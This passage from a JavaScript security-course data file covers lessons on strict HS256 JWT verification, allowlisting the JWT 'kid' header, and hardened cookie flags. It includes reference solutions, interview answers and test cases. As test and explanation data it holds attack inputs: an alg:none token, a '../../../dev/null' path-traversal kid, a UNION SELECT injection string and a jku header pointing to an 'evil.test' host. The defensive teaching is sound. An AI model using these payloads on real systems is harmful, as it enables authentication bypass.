  const ALPHA = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_';
  let out = '';
  for (let i = 0; i < bytes.length; i += 3) {
    const b0 = bytes[i], h1 = i + 1 < bytes.length, h2 = i + 2 < bytes.length;
    const b1 = h1 ? bytes[i + 1] : 0, b2 = h2 ? bytes[i + 2] : 0;
    const t = (b0 << 16) | (b1 << 8) | b2;
    out += ALPHA[(t >> 18) & 0x3f] + ALPHA[(t >> 12) & 0x3f];
    if (h1) out += ALPHA[(t >> 6) & 0x3f];
    if (h2) out += ALPHA[t & 0x3f];
  }
  return out;
}
function _base64UrlDecodeUtf8(b64u) {
  const ALPHA = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_';
  const rev = new Map();
  for (let i = 0; i < ALPHA.length; i++) rev.set(ALPHA[i], i);
  if (!b64u || !/^[A-Za-z0-9\-_]+$/.test(b64u) || b64u.length % 4 === 1) return null;
  const bytes = [];
  for (let i = 0; i < b64u.length; i += 4) {
    const c0 = rev.get(b64u[i]), c1 = rev.get(b64u[i + 1]);
    const c2 = i + 2 < b64u.length ? rev.get(b64u[i + 2]) : null;
    const c3 = i + 3 < b64u.length ? rev.get(b64u[i + 3]) : null;
    bytes.push((c0 << 2) | (c1 >> 4));
    if (c2 !== null) bytes.push(((c1 & 0x0f) << 4) | (c2 >> 2));
    if (c3 !== null) bytes.push(((c2 & 0x03) << 6) | c3);
  }
  let out = '';
  for (let i = 0; i < bytes.length; ) {
    const b = bytes[i];
    if (b < 0x80) { out += String.fromCodePoint(b); i += 1; }
    else if ((b & 0xe0) === 0xc0) { out += String.fromCodePoint(((b & 0x1f) << 6) | (bytes[i + 1] & 0x3f)); i += 2; }
    else if ((b & 0xf0) === 0xe0) { out += String.fromCodePoint(((b & 0x0f) << 12) | ((bytes[i + 1] & 0x3f) << 6) | (bytes[i + 2] & 0x3f)); i += 3; }
    else { out += String.fromCodePoint(((b & 0x07) << 18) | ((bytes[i + 1] & 0x3f) << 12) | ((bytes[i + 2] & 0x3f) << 6) | (bytes[i + 3] & 0x3f)); i += 4; }
  }
  return out;
}
function _sha256Bytes(inputBytes) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice(), bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}
function _hmacSha256Bytes(secret, message) {
  let k = _utf8Bytes(secret);
  if (k.length > 64) k = _sha256Bytes(k);
  const pk = new Array(64).fill(0);
  for (let i = 0; i < k.length; i++) pk[i] = k[i];
  const inner = _sha256Bytes(pk.map(b => b ^ 0x36).concat(_utf8Bytes(message)));
  return _sha256Bytes(pk.map(b => b ^ 0x5c).concat(inner));
}

function verifyJwtStrict(token, secret, opts) {
  if (typeof token !== 'string') return { valid: false, error: 'MALFORMED_TOKEN', claims: null };
  const parts = token.split('.');
  if (parts.length !== 3 || !parts[0] || !parts[1] || !parts[2]) {
    return { valid: false, error: 'MALFORMED_TOKEN', claims: null };
  }

  let header;
  try {
    const hdrJson = _base64UrlDecodeUtf8(parts[0]);
    if (!hdrJson) return { valid: false, error: 'MALFORMED_TOKEN', claims: null };
    header = JSON.parse(hdrJson);
  } catch {
    return { valid: false, error: 'MALFORMED_TOKEN', claims: null };
  }

  if (!header || header.alg !== 'HS256') {
    return { valid: false, error: 'UNSUPPORTED_ALGORITHM', claims: null };
  }

  const expectedSig = _base64UrlEncodeBytes(_hmacSha256Bytes(secret, parts[0] + '.' + parts[1]));
  const sig = parts[2];
  let diff = expectedSig.length ^ sig.length;
  const maxL = Math.max(expectedSig.length, sig.length);
  for (let i = 0; i < maxL; i++) {
    const ca = expectedSig.length > 0 ? expectedSig.charCodeAt(i % expectedSig.length) : 0;
    const cb = sig.length > 0 ? sig.charCodeAt(i % sig.length) : 0;
    diff |= ca ^ cb;
  }
  if (diff !== 0) {
    return { valid: false, error: 'INVALID_SIGNATURE', claims: null };
  }

  let payload;
  try {
    const payJson = _base64UrlDecodeUtf8(parts[1]);
    if (!payJson) return { valid: false, error: 'MALFORMED_TOKEN', claims: null };
    payload = JSON.parse(payJson);
  } catch {
    return { valid: false, error: 'MALFORMED_TOKEN', claims: null };
  }

  if (payload.iss !== opts.expectedIssuer || payload.aud !== opts.expectedAudience) {
    return { valid: false, error: 'INVALID_ISS_AUD', claims: null };
  }

  const skew = opts.clockSkewSec || 0;
  if (typeof payload.exp !== 'number' || opts.nowSec > payload.exp + skew) {
    return { valid: false, error: 'TOKEN_EXPIRED', claims: null };
  }
  if (payload.nbf !== undefined && opts.nowSec + skew < payload.nbf) {
    return { valid: false, error: 'TOKEN_NOT_YET_VALID', claims: null };
  }

  return { valid: true, error: null, claims: payload };
}`,
      hints: [
        'Reject non-3-part tokens or empty signature segments immediately before parsing.',
        'Enforce <code>header.alg === "HS256"</code> and run constant-time signature validation BEFORE trusting <code>exp</code>, <code>iss</code>, or <code>aud</code>.'
      ],
      tests: [
        {
          description: 'Rejects unsigned alg:none bypass tokens immediately',
          input: [
            'eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsImlzcyI6Im5leHVzIiwiYXVkIjoiYXBpIiwiZXhwIjoyMDAwMDAwMDAwfQ.',
            'secret',
            { nowSec: 1700000000, expectedIssuer: 'nexus', expectedAudience: 'api' }
          ],
          expected: { valid: false, error: 'MALFORMED_TOKEN', claims: null }
        },
        {
          description: 'Rejects RS256/HS384 header with UNSUPPORTED_ALGORITHM even if signature non-empty',
          input: [
            'eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIn0.ZmFrZXNpZw',
            'secret',
            { nowSec: 1700000000, expectedIssuer: 'nexus', expectedAudience: 'api' }
          ],
          expected: { valid: false, error: 'UNSUPPORTED_ALGORITHM', claims: null }
        },
        {
          description: 'Validates authentic HS256 JWT within exp and iss/aud',
          input: [
            'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1MSIsImlhdCI6MTcwMDAwMDAwMCwiZXhwIjoxNzAwMDAwOTAwLCJpc3MiOiJuZXh1cyIsImF1ZCI6ImFwaSJ9.08PZG9KgBrjy4XCBBpoDvUCVLdk4u57EsGzHONGIkiQ',
            'nexus-key',
            { nowSec: 1700000100, expectedIssuer: 'nexus', expectedAudience: 'api' }
          ],
          expected: { valid: true, error: null, claims: { sub: 'u1', iat: 1700000000, exp: 1700000900, iss: 'nexus', aud: 'api' } }
        },
        {
          description: 'Rejects authentic HS256 JWT once exp is exceeded beyond clock skew',
          input: [
            'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1MSIsImlhdCI6MTcwMDAwMDAwMCwiZXhwIjoxNzAwMDAwMTAwLCJpc3MiOiJuZXh1cyIsImF1ZCI6ImFwaSJ9.57A1IjaYfZ0XswICUlr1q7LL33X5uumGLxMveEkcYHU',
            'nexus-key',
            { nowSec: 1700000200, expectedIssuer: 'nexus', expectedAudience: 'api', clockSkewSec: 10 }
          ],
          expected: { valid: false, error: 'TOKEN_EXPIRED', claims: null }
        }
      ]
    },
    {
      id: 'sec-11',
      title: 'JWT `kid` Header Path-Traversal & JWK Allowlist Guard',
      tier: 'Tier 2: Stateless JWT, Session Hardening & Token Lifecycle',
      difficulty: 'Hard',
      xp: 175,
      conceptExplanation: `<h4>Stopping Key-ID (<code>kid</code>) Injection &amp; SSRF Exploits</h4>
<p>To support key rotation, JWT headers include a Key ID <code>{"alg":"RS256","kid":"key-2026-11"}</code> telling the server which public key verifies the signature. Vulnerable implementations trust <code>kid</code> directly in file paths (<code>readFileSync('/keys/' + header.kid)</code> → attacker passes <code>"../../../dev/null"</code> and signs HS256 with empty string!) or SQL queries (<code>WHERE id = '$kid'</code> → SQLi injecting known HMAC secret!) or fetch arbitrary <code>jku</code> URLs (SSRF!).</p>
<p><strong>Defense:</strong> Validate <code>kid</code> against a strict alphanumeric regex <code>/^[a-zA-Z0-9_-]{1,64}$/</code>, look up <em>only</em> inside a trusted static/cached JWKS dictionary (using <code>Object.hasOwn</code> to block <code>"__proto__"</code> / <code>"constructor"</code>!), verify key status is active, and ignore untrusted <code>jku</code>/<code>x5u</code> headers completely.</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Whitelisting Public Signing Keys in OIDC/JWKS Lookup',
        explanation: 'Never resolve local files or dynamic external URLs from an incoming JWT jku/kid header inside a Mendix authentication handler; strictly match kid via Map lookup against pre-fetched trusted IdP JWKS keys.'
      },
      interviewQuestion: {
        targetFirms: 'Okta, Trail of Bits, HackerOne, Google',
        question: 'Describe three real-world vulnerabilities triggered by trusting `kid`, `jku`, or `jwk` headers inside a JWT.',
        whatInterviewerExpects: '(1) `kid` path traversal (`../../../dev/null`) yielding empty HMAC key; (2) `kid` SQL injection (`\' UNION SELECT \'knownkey\'`); (3) `jku`/`x5u` SSRF or attacker-embedded `jwk` self-signed header.',
        trapToAvoid: 'Checking only `..` instead of strict allowlist regex + trusted pre-registered JWKS dictionary lookup.',
        modelAnswer: '<p>Trusting untrusted JWT headers exposes: (1) <strong>Path Traversal</strong> (<code>kid: "../../dev/null"</code> makes the server read 0 bytes as the secret); (2) <strong>SQL Injection</strong> in DB key lookups (injecting an attacker-chosen string); and (3) <strong>Self-Signed <code>jwk</code> / <code>jku</code> SSRF</strong> where the attacker embeds their own public key or malicious JWKS URL. Fix: strictly allowlist <code>kid</code> syntax, ignore embedded <code>jwk</code>/<code>jku</code>, and resolve solely from a safe-keyed local JWKS registry.</p>'
      },
      beginnerGuide: [
        "<h4>Why JWT <code>kid</code> Validation Exists</h4>",
        "<p>When an auth server rotates its signing keys every month, old and new JWTs coexist briefly. So the JWT header carries a Key ID like <code>{\"kid\":\"key-2026-11\"}</code> telling the API which key to verify with. If the API uses that untrusted string inside a file path or SQL query or URL fetch, attackers turn key lookup into full server compromise!</p>",
        "<h4>Real-World Attacks Without <code>kid</code> Hardening</h4>",
        "<ul>",
        "  <li><strong>Path Traversal:</strong> Sending <code>\"kid\": \"../../../dev/null\"</code> tricks naive file-reading verifiers into loading an empty file as the HMAC key, letting the attacker sign admin tokens with an empty secret!</li>",
        "  <li><strong>SQL Injection:</strong> Querying <code>\"SELECT secret FROM keys WHERE id = '\" + kid + \"'\"</code> lets attackers inject <code>' UNION SELECT 'known_secret' --</code>.</li>",
        "  <li><strong>Self-Signed <code>jwk</code> / <code>jku</code> SSRF:</strong> Trusting embedded public keys or arbitrary JWKS URLs inside the JWT header lets attackers sign tokens with their own private key!</li>",
        "</ul>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Reject embedded key material:</strong> Strip or reject untrusted <code>jwk</code>, <code>jku</code>, and <code>x5u</code> headers completely unless explicitly pinned.</li>",
        "  <li><strong>Enforce strict syntax allowlist on <code>kid</code>:</strong> Require <code>^[a-zA-Z0-9_-]{1,64}$</code>—zero slashes, dots, spaces, or quotes.</li>",
        "  <li><strong>Lookup via in-memory Map/Dictionary only:</strong> Never build file paths, SQL strings, or HTTP URLs from <code>kid</code>; fetch solely from a pre-loaded trusted JWKS registry.</li>",
        "  <li><strong>Bind algorithm to the stored key entry:</strong> Verify the token <code>alg</code> matches the key entry's designated algorithm.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix OIDC/SAML modules cache IdP JWKS public keys in persistent/memory entities keyed by <code>kid</code>. Custom Java Actions verifying JWTs should look up keys from an exact <code>Map&lt;String, JWK&gt;</code> populated only from the configured IdP metadata URI—never resolving files or dynamic URLs from JWT headers.",
        inFullStack: "Full-stack Node/Edge services match <code>header.kid</code> strictly via own-property Map lookup against a pre-fetched trusted JWKS registry and reject prototype keys (<code>__proto__</code>) or path characters.",
        mentalBridge: "A JWT <code>kid</code> is solely a lookup key into a pre-approved server dictionary—never a filesystem path, SQL fragment, or network URL."
      },
      realtimeExample: {
        title: "NexusTrade Hardened JWKS Key Resolver",
        scenario: "During key rotation, NexusTrade refreshes its IdP JWKS keys into an immutable <code>Map</code> every 5 minutes and resolves incoming JWT <code>kid</code> headers strictly through regex validation + Map lookup.",
        code: [
          "const SAFE_KID_RE = /^[a-zA-Z0-9_-]{1,64}$/;",
          "",
          "export function resolveTrustedPublicKey(header, jwksMap) {",
          "  if (!header || typeof header !== 'object') throw new Error('INVALID_HEADER');",
          "  // Never trust attacker-supplied jwk / jku / x5u header fields",
          "  if ('jwk' in header || 'jku' in header || 'x5u' in header) {",
          "    throw new Error('UNTRUSTED_KEY_HEADER_FORBIDDEN');",
          "  }",
          "  if (typeof header.kid !== 'string' || !SAFE_KID_RE.test(header.kid)) {",
          "    throw new Error('INVALID_KID_FORMAT');",
          "  }",
          "  const keyRecord = jwksMap.get(header.kid);",
          "  if (!keyRecord || keyRecord.alg !== header.alg) {",
          "    throw new Error('UNKNOWN_OR_MISMATCHED_KEY');",
          "  }",
          "  return keyRecord;",
          "}"
        ].join('\n'),
        walkthrough: "Using a <code>Map</code> instead of a plain JS object stops prototype-pollution lookup hits like <code>kid: \"toString\"</code>, rejecting <code>jwk/jku/x5u</code> prevents attacker key injection, and requiring <code>keyRecord.alg === header.alg</code> stops algorithm confusion."
      },
      interviewQuestions: [
        {
          targetFirms: "Okta, Trail of Bits, HackerOne, Google",
          question: "Describe three real-world vulnerabilities triggered by trusting `kid`, `jku`, or `jwk` headers inside a JWT.",
          whatInterviewerExpects: "(1) `kid` path traversal (`../../../dev/null`) yielding empty HMAC key; (2) `kid` SQL injection (`' UNION SELECT 'knownkey'`); (3) `jku`/`x5u` SSRF or attacker-embedded `jwk` self-signed header.",
          trapToAvoid: "Checking only `..` instead of strict allowlist regex + trusted pre-registered JWKS dictionary lookup.",
          modelAnswer: "<p>Trusting untrusted JWT headers exposes: (1) <strong>Path Traversal</strong> (<code>kid: \"../../dev/null\"</code> makes the server read 0 bytes as the secret); (2) <strong>SQL Injection</strong> in DB key lookups (injecting an attacker-chosen string); and (3) <strong>Self-Signed <code>jwk</code> / <code>jku</code> SSRF</strong> where the attacker embeds their own public key or malicious JWKS URL. Fix: strictly allowlist <code>kid</code> syntax, ignore embedded <code>jwk</code>/<code>jku</code>, and resolve solely from a safe-keyed local JWKS registry.</p>"
        },
        {
          targetFirms: "Okta, Trail of Bits, HackerOne",
          question: "If an auth server rotates its signing key and a legitimate client arrives with a brand-new <code>kid</code> not yet in your 5-minute JWKS cache, how do you handle refresh without creating a DoS vector?",
          whatInterviewerExpects: "Validate <code>kid</code> format first, allow a rate-limited / single-flight on-demand JWKS refresh (e.g., max once per 10–30 seconds) rather than blindly hammering the IdP on every random bogus <code>kid</code>.",
          trapToAvoid: "Triggering an unthrottled HTTP fetch to the IdP on every unknown <code>kid</code> (lets attackers DDoS your IdP!).",
          modelAnswer: "<p>Validate <code>kid</code> syntax first, then trigger a <strong>cooldown-throttled, single-flight JWKS refresh</strong> (for example, at most once every 30 seconds across concurrent requests). That ensures seamless zero-downtime key rollovers while preventing attackers from flooding your IdP with fake <code>kid</code> cache misses.</p>"
        },
        {
          targetFirms: "Google, Auth0",
          question: "Why does using a plain JS object <code>jwksObj[header.kid]</code> pose a subtle bug compared to <code>new Map()</code> or <code>Object.hasOwn()</code>?",
          whatInterviewerExpects: "Sending <code>kid: \"constructor\"</code> or <code>\"toString\"</code> resolves to inherited <code>Object.prototype</code> functions on plain objects unless guarded with <code>Object.hasOwn</code> or <code>Map</code>.",
          trapToAvoid: "Checking <code>if (jwksObj[kid])</code> without own-property protection.",
          modelAnswer: "<p>Plain objects inherit properties from <code>Object.prototype</code>, so <code>jwksObj[\"toString\"]</code> is truthy! Even if crypto verification later fails, prototype lookups cause crashes or logic bypasses. Always store key registries in an ES6 <code>Map</code>.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>selectVerificationKey(header, jwksRegistry)</code>.</p>
<ul>
  <li><code>header</code>: parsed JWT header object (may have attacker-crafted <code>kid</code>, <code>jku</code>, <code>jwk</code>!).</li>
  <li><code>jwksRegistry</code>: dictionary <code>{ [kid]: { alg: string, active: boolean, keyMaterial: string } }</code>.</li>
</ul>
<p>Validation steps:</p>
<ol>
  <li>If <code>header.jku !== undefined || header.jwk !== undefined || header.x5u !== undefined</code> → reject with <code>{ ok: false, error: 'FORBIDDEN_INLINE_KEY_HEADER', key: null }</code>.</li>
  <li>Require <code>typeof header.kid === 'string'</code> matching <code>/^[a-zA-Z0-9_-]{1,64}$/</code> (reject traversal/SQLi/prototype strings with <code>'INVALID_KID_FORMAT'</code>).</li>
  <li>Check <code>Object.prototype.hasOwnProperty.call(jwksRegistry, header.kid)</code> (else <code>'UNKNOWN_KID'</code>).</li>
  <li>Require <code>entry.active === true</code> (else <code>'REVOKED_KID'</code>) and <code>entry.alg === header.alg</code> (else <code>'ALGORITHM_MISMATCH'</code>).</li>
</ol>
<p>On success return <code>{ ok: true, error: null, key: entry }</code>.</p>`,
      functionName: 'selectVerificationKey',
      starterCode: `/**
 * @param {Object} header
 * @param {Object} jwksRegistry
 */
function selectVerificationKey(header, jwksRegistry) {
  // Implement strict JWT kid allowlist + inline JWK/JKU rejection
}`,
      referenceSolution: `function selectVerificationKey(header, jwksRegistry) {
  if (!header || typeof header !== 'object') {
    return { ok: false, error: 'INVALID_KID_FORMAT', key: null };
  }
  if (header.jku !== undefined || header.jwk !== undefined || header.x5u !== undefined) {
    return { ok: false, error: 'FORBIDDEN_INLINE_KEY_HEADER', key: null };
  }
  if (typeof header.kid !== 'string' || !/^[a-zA-Z0-9_-]{1,64}$/.test(header.kid)) {
    return { ok: false, error: 'INVALID_KID_FORMAT', key: null };
  }
  if (!Object.prototype.hasOwnProperty.call(jwksRegistry, header.kid)) {
    return { ok: false, error: 'UNKNOWN_KID', key: null };
  }
  const entry = jwksRegistry[header.kid];
  if (!entry.active) {
    return { ok: false, error: 'REVOKED_KID', key: null };
  }
  if (entry.alg !== header.alg) {
    return { ok: false, error: 'ALGORITHM_MISMATCH', key: null };
  }
  return { ok: true, error: null, key: { ...entry } };
}`,
      hints: [
        'Reject <code>jku</code>, <code>jwk</code>, and <code>x5u</code> headers unconditionally before inspecting <code>kid</code>.',
        'Use <code>Object.prototype.hasOwnProperty.call(jwksRegistry, header.kid)</code> plus strict regex so prototype keys like <code>toString</code> or path strings like <code>../../dev/null</code> are safely blocked.'
      ],
      tests: [
        {
          description: 'Blocks path-traversal and SQLi payloads in kid header',
          input: [
            { alg: 'HS256', kid: '../../../dev/null' },
            { 'key-1': { alg: 'HS256', active: true, keyMaterial: 'pub' } }
          ],
          expected: { ok: false, error: 'INVALID_KID_FORMAT', key: null }
        },
        {
          description: 'Blocks embedded attacker jwk or jku SSRF header',
          input: [
            { alg: 'RS256', kid: 'key-1', jku: 'https://evil.test/jwks.json' },
            { 'key-1': { alg: 'RS256', active: true, keyMaterial: 'pub' } }
          ],
          expected: { ok: false, error: 'FORBIDDEN_INLINE_KEY_HEADER', key: null }
        },
        {
          description: 'Blocks RS256-to-HS256 confusion via key alg mismatch and allows valid lookup',
          input: [
            { alg: 'HS256', kid: 'rsa-2026' },
            { 'rsa-2026': { alg: 'RS256', active: true, keyMaterial: 'rsa-pub' } }
          ],
          expected: { ok: false, error: 'ALGORITHM_MISMATCH', key: null }
        }
      ]
    },
    {
      id: 'sec-12',
      title: 'Hardened Cookie Builder (`HttpOnly`, `SameSite`, `__Host-`)',
      tier: 'Tier 2: Stateless JWT, Session Hardening & Token Lifecycle',
      difficulty: 'Beginner',
      xp: 125,
      conceptExplanation: `<h4>Why Storing JWTs in <code>localStorage</code> Fails XSS Defense</h4>
<p>Any JavaScript executing on your page (including compromised npm dependencies or XSS payloads) can read <code>window.localStorage.getItem('token')</code> and exfiltrate it instantly. Sealing session tokens inside an <strong><code>HttpOnly</code> Cookie</strong> makes them completely invisible to <code>document.cookie</code> and client JS!</p>
<ul>
  <li><code>HttpOnly</code>: Blocks JavaScript DOM access.</li>
  <li><code>Secure</code>: Sent exclusively over HTTPS TLS.</li>
  <li><code>SameSite=Strict</code> (or <code>Lax</code> for OAuth redirects): Mitigates Cross-Site Request Forgery (CSRF).</li>
  <li><code>__Host-</code> Cookie Name Prefix: Browser enforces <code>Secure</code>, <code>Path=/</code>, and NO <code>Domain</code> attribute—preventing subdomain cookie tossing attacks from compromised sibling subdomains!</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: XASSESSIONID Cookie Hardening in Mendix Runtime',
        explanation: 'Mendix Runtime flags XASSESSIONID with HttpOnly and SameSite=Lax/Strict. In a decoupled React 18 + Next.js/Express BFF, always mirror these flags plus the __Host- prefix on auth cookies.'
      },
      interviewQuestion: {
        targetFirms: 'Vercel, Shopify, Meta, Cloudflare',
        question: 'Where should you store JWTs in a React SPA, and what exact protections does the `__Host-` cookie prefix add beyond `HttpOnly; Secure`?',
        whatInterviewerExpects: 'Never in localStorage/sessionStorage (XSS steals them); store inside HttpOnly, Secure, SameSite=Strict/Lax cookies via a BFF. `__Host-` additionally enforces Path=/ and forbids Domain=, preventing compromised subdomains (`blog.example.com`) from overwriting cookies on `app.example.com`.',
        trapToAvoid: 'Claiming `HttpOnly` alone stops CSRF (it stops XSS theft, NOT CSRF!) or forgetting subdomain cookie-tossing.',
        modelAnswer: '<p>Never store JWTs in <code>localStorage</code> or JS-readable cookies—any third-party script or XSS steals them immediately. Store them in <code>HttpOnly; Secure; SameSite=Strict</code> cookies set by the backend. Adding the <code>__Host-</code> prefix forces browsers to reject the cookie unless <code>Secure</code> is set, <code>Path=/</code>, and <code>Domain</code> is omitted—stopping subdomain cookie-tossing attacks.</p>'
      },
      beginnerGuide: [
        "<h4>Why Hardened Cookies Matter</h4>",
        "<p>Many tutorials tell React developers to save JWT tokens inside <code>window.localStorage</code>. That is dangerously fragile: if a single third-party analytics script, browser extension, or XSS bug runs 3 lines of JavaScript on your site, it reads <code>localStorage</code> and steals every logged-in user's token instantly!</p>",
        "<h4>Real-World Breaches &amp; Cookie Attacks</h4>",
        "<p>Beyond XSS token theft, poorly configured cookies suffer from two sneaky attacks: <strong>MITM Downgrades</strong> (if <code>Secure</code> is missing, an HTTP link on public Wi-Fi leaks the cookie in plaintext) and <strong>Subdomain Cookie Tossing</strong> (if an attacker compromises <code>marketing.company.com</code>, they can overwrite cookies for <code>app.company.com</code> unless the <code>__Host-</code> prefix is enforced).</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong><code>HttpOnly</code>:</strong> Makes the cookie completely invisible to <code>document.cookie</code> and JavaScript (blocks XSS exfiltration).</li>",
        "  <li><strong><code>Secure</code>:</strong> Tells the browser to transmit the cookie strictly over encrypted HTTPS connections.</li>",
        "  <li><strong><code>SameSite=Strict</code> (or <code>Lax</code>):</strong> Stops malicious third-party websites from silently attaching your session cookie on cross-site requests (defending against CSRF).</li>",
        "  <li><strong><code>__Host-</code> prefix + <code>Path=/</code> + no <code>Domain</code>:</strong> Forces browsers to reject the cookie unless HTTPS is active, path is <code>/</code>, and no parent/sibling domain can overwrite it.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Runtime automatically sets <code>XASSESSIONID</code> with <code>HttpOnly</code>, <code>Secure</code> (on HTTPS), and configurable <code>SameSite</code> flags. When decoupling a React 18 SPA from Mendix, never expose session tokens in <code>localStorage</code>; terminate OAuth/OIDC in a Next.js/Node BFF issuing <code>__Host-</code> cookies.",
        inFullStack: "Full-stack BFF gateways serialize <code>Set-Cookie: __Host-nexus_sid=...; Path=/; HttpOnly; Secure; SameSite=Strict; Max-Age=900</code> so React never touches raw bearer secrets while authenticated API calls send cookies automatically.",
        mentalBridge: "<code>HttpOnly</code> keeps secrets away from JavaScript; <code>Secure</code> keeps them off plaintext HTTP; <code>SameSite</code> + <code>__Host-</code> bind them strictly to your exact origin."
      },
      realtimeExample: {
        title: "NexusTrade Auth BFF Cookie Serialization Helper",
        scenario: "When a trader completes OAuth PKCE login at the NexusTrade BFF callback, the server seals the access token inside a hardened <code>__Host-</code> cookie rather than returning it in JSON to React.",
        code: [
          "export function setAuthCookie(res, sessionToken, ttlSeconds = 900) {",
          "  const directives = [",
          "    `__Host-nexus_at=${sessionToken}`,",
          "    'Path=/',",
          "    'HttpOnly',",
          "    'Secure',",
          "    'SameSite=Strict',",
          "    `Max-Age=${ttlSeconds}`",
          "  ];",
          "  res.append('Set-Cookie', directives.join('; '));",
          "}"
        ].join('\n'),
        walkthrough: "Notice <code>Domain</code> is deliberately omitted and <code>Path=/</code> is pinned so the browser honors the strict <code>__Host-</code> prefix contract, preventing sibling subdomains (like <code>docs.nexustrade.io</code>) from tossing fake session cookies onto <code>app.nexustrade.io</code>."
      },
      interviewQuestions: [
        {
          targetFirms: "Vercel, Shopify, Meta, Cloudflare",
          question: "Where should you store JWTs in a React SPA, and what exact protections does the `__Host-` cookie prefix add beyond `HttpOnly; Secure`?",
          whatInterviewerExpects: "Never in localStorage/sessionStorage (XSS steals them); store inside HttpOnly, Secure, SameSite=Strict/Lax cookies via a BFF. `__Host-` additionally enforces Path=/ and forbids Domain=, preventing compromised subdomains (`blog.example.com`) from overwriting cookies on `app.example.com`.",
          trapToAvoid: "Claiming `HttpOnly` alone stops CSRF (it stops XSS theft, NOT CSRF!) or forgetting subdomain cookie-tossing.",
          modelAnswer: "<p>Never store JWTs in <code>localStorage</code> or JS-readable cookies—any third-party script or XSS steals them immediately. Store them in <code>HttpOnly; Secure; SameSite=Strict</code> cookies set by the backend. Adding the <code>__Host-</code> prefix forces browsers to reject the cookie unless <code>Secure</code> is set, <code>Path=/</code>, and <code>Domain</code> is omitted—stopping subdomain cookie-tossing attacks.</p>"
        },
        {
          targetFirms: "Vercel, Shopify, Cloudflare",
          question: "When should a login session cookie use <code>SameSite=Lax</code> instead of <code>SameSite=Strict</code>?",
          whatInterviewerExpects: "With <code>SameSite=Strict</code>, clicking a link to your app from Slack, Gmail, or an OAuth IdP redirect omits the cookie on initial navigation (appearing logged out!). <code>SameSite=Lax</code> sends cookies on safe top-level GET navigations while blocking cross-site POST/fetch CSRF.",
          trapToAvoid: "Blindly setting <code>SameSite=Strict</code> on primary UI session cookies without testing external links or OAuth redirects.",
          modelAnswer: "<p><code>SameSite=Strict</code> withholds cookies even when a user clicks a legitimate link from Gmail, Jira, or an OAuth redirect back to your app—making users look logged out until reload. In practice, many apps use <code>SameSite=Lax</code> for the main top-level session cookie (or pair a <code>Lax</code> session cookie with a <code>Strict</code> privilege/CSRF cookie) alongside explicit CSRF token checks.</p>"
        },
        {
          targetFirms: "Meta, Stripe",
